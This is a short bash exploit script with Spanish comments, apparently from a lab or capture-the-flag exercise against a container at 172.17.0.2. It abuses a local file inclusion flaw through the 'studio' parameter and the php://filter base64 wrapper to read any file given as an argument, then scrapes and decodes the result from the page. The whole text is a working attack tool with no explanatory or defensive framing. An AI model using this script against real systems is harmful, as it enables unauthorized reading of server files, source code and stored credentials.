#!/usr/bin/env bash
# Uso: ./lfi_read.sh </ruta/archivo>  — lee archivos via LFI (php://filter)
TARGET="http://172.17.0.2"
B64=$(curl -s --get --data-urlencode "studio=php://filter/convert.base64-encode/resource=$1" "$TARGET" \
  | sed -n '/<main/,/<\/main>/p' | tr -d ' \n' | sed 's/<mainclass="content">//; s|</main>||')
[[ -z "$B64" ]] && { echo "[!] No se pudo leer: $1"; exit 1; }
echo "$B64" | base64 -d 2>/dev/null || echo "[!] Base64 inválido para: $1"
